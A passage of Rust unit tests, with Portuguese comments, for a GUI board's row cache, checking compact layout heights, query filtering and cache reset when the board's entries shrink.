            }
            assert_eq!(slow.rows.iter().map(|r| (r.fold, r.end)).collect::<Vec<_>>(), rows.rows.iter().map(|r| (r.fold, r.end)).collect::<Vec<_>>());
            // Aberta, ou buscando, cada aviso tem a sua linha.
            assert!(rows.update(ui.painter(), &entries, &empty_n, key(false, vec![2], ""), &p));
            assert_eq!(rows.rows.len(), 6);
            assert!(rows.update(ui.painter(), &entries, &empty_n, key(false, Vec::new(), "aviso"), &p));
            assert_eq!(rows.rows.len(), 3);
            // Compacto: as mesmas linhas, mais baixas.
            let mut comfy = BoardRows::default();
            let mut compact = BoardRows::default();
            assert!(comfy.update(ui.painter(), &entries, &empty_n, key(false, vec![2], ""), &p) && compact.update(ui.painter(), &entries, &empty_n, key(true, vec![2], ""), &p));
            assert_eq!(comfy.rows.len(), compact.rows.len());
            assert!(compact.total < comfy.total, "{} < {}", compact.total, comfy.total);
        });
    }

    #[test]
    fn the_row_cache_starts_over_when_the_board_shrinks() {
        let (app, id, root) = demo("shrink", "board");
        let ctx = headless();
        let p = theme::LIGHT;
        let entries = app.swarms[&id].entries.clone();
        let key = || RowsKey { swarm: id.clone(), query: String::new(), agent: None, pair: None, channel: None, width: 600, news: 0, compact: false, open_notes: Vec::new() };
        let mut rows = BoardRows::default();
        let empty_n: HashSet<String> = HashSet::new();
        let _ = ctx.run_ui(input(0.0, vec![]), |ui| {
            assert!(rows.update(ui.painter(), &entries, &empty_n, key(), &p));
            let all = rows.rows.len();
            assert!(all > 4 && rows.done == entries.len());
            // O arquivo do quadro foi trocado por um menor: nada do que foi medido antes vale.
            let half = &entries[..entries.len() / 2];
            assert!(rows.update(ui.painter(), half, &empty_n, key(), &p));
            assert_eq!(rows.done, half.len());
            assert_eq!(rows.rows.len(), half.iter().filter(|x| view::shown(x)).count());
            assert!(rows.rows.len() < all && rows.rows.iter().all(|r| (r.idx as usize) < half.len()));
        });
        close(app, root);
    }
}
